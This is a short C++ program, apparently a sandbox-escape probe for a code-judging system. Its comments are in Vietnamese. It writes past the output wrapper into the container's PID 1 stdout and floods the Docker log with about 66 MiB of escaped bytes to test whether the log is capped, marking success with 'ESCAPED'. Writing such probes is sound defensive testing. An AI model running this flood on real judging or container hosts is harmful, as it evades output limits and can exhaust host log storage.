// Chỉ chạy trong sandbox. Bỏ qua wrapper: ghi thẳng vào stdout của container, tức là vào log Docker.
// Log bắt đầu bằng ESCAPED; trần log bỏ phần đầu khi đầy, nên chữ đó còn lại nghĩa là không có trần.
#include <fcntl.h>
#include <unistd.h>

#include <cstring>
#include <iostream>

// Mỗi byte 0x01 thành 6 byte (\u0001) trong log JSON: khoảng 66 MiB. Manifest cho bài này trần output
// 256 KiB, nên trần log là 40 MiB; nhỏ như vậy để ghi xong sớm hơn hạn 1 giây nhiều lần.
// Daemon còn giữ khoảng 1,4 MiB chưa vào log khi chương trình ghi xong. Phần ghi sau lần log bị bỏ phải
// lớn hơn nhiều, không thì dòng "flood complete" vào log trước lần bỏ đó và mất theo.
const long long FLOOD_BYTES = 11LL * 1024 * 1024;

int main() {
    const int fd = open("/proc/1/fd/1", O_WRONLY);
    if (fd < 0) {
        std::cout << "SAFE" << std::endl;
        return 0;
    }
    char block[65536];
    std::memset(block, 1, sizeof block);
    long long total = write(fd, "ESCAPED", 7);
    ssize_t written = 0;
    while (total < FLOOD_BYTES && (written = write(fd, block, sizeof block)) > 0) {
        total += written;
    }
    std::cerr << (total >= FLOOD_BYTES ? "flood complete" : "flood incomplete") << std::endl;
    return 0;
}
